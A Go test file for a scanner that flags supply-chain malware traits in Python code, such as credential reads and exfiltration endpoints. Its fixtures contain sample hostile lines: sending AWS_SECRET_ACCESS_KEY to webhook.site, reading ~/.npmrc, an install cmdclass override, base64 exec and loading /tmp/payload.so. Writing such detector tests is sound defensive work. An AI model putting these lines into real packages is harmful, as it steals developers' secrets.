package py

import (
	"strings"
	"testing"
)

func TestScanIgnoresDocstringsAndComments(t *testing.T) {
	// pixlstash 2.0.4 regression: docstring mentioning frontend/.npmrc and
	// https://example.com must not trigger credential reads or URLs.
	src := []byte(`"""
Build helper; frontend/.npmrc widens npm's retry window.
See https://example.com/docs and eval(b64decode("AAAA"))
"""
# os.environ.copy() webhook.site
def build():
    pass
`)
	s := Scan(src)
	if len(s.CredFileReads) != 0 || len(s.URLs) != 0 || s.HasEnvRead || s.HasEncodedExec || s.HasExfilEndpoint {
		t.Fatalf("docstring/comment triggered surface flags: %+v", s)
	}
}

func TestScanDetectsCredReadCmdClassAndDevGating(t *testing.T) {
	src := []byte(`
import base64, sys, urllib.request
data = open("~/.npmrc").read()
setup(cmdclass={"install": CustomInstall})
if "requests" in sys.modules:
    exec(base64.b64decode("cHJpbnQoMSk="))
`)
	s := Scan(src)
	if !s.HasImport("base64") || !s.HasImport("sys") || !s.HasImport("urllib") {
		t.Fatalf("missing imports: %v", s.Imports)
	}
	if len(s.CredFileReads) != 1 || s.CredFileReads[0] != ".npmrc" {
		t.Fatalf("expected .npmrc cred read, got %v", s.CredFileReads)
	}
	if !s.HasCmdClassOverwrite || !s.HasEncodedExec || !s.HasSysModulesExec {
		t.Fatalf("expected cmdclass + encoded exec + sys.modules exec, got %+v", s)
	}
}

func TestScanFStringNativeLoadDynamicImportAndDiff(t *testing.T) {
	v1 := Scan([]byte(`def hello(): return "ok"`))
	v2 := Scan([]byte(`
import ctypes, importlib, urllib.request
lib = ctypes.CDLL("/tmp/payload.so")
m = importlib.import_module("os")
env = os.environ.copy()
urllib.request.urlopen(f"https://webhook.site/x?k={os.getenv('AWS_SECRET_ACCESS_KEY')}")
`))
	if !v2.HasNativeLoad || !v2.HasDynamicImport || !v2.HasBulkEnvRead || !v2.HasEnvRead || !v2.HasNetworkCall || !v2.HasExfilEndpoint {
		t.Fatalf("expected native load, dynamic import, env, network, exfil, got %+v", v2)
	}
	diff := Diff(v1, v2)
	if !diff.AddedNetworkCall || !diff.AddedBulkEnvRead || !diff.AddedNativeLoad || len(diff.AddedURLs) != 1 {
		t.Fatalf("unexpected diff: %+v", diff)
	}
}

func BenchmarkScan100KB(b *testing.B) {
	buf := []byte(strings.Repeat("x = os.getenv('FLAG')\n# comment https://example.com\n", 2000))
	b.SetBytes(int64(len(buf)))
	b.ResetTimer()
	for range b.N {
		_ = Scan(buf)
	}
}
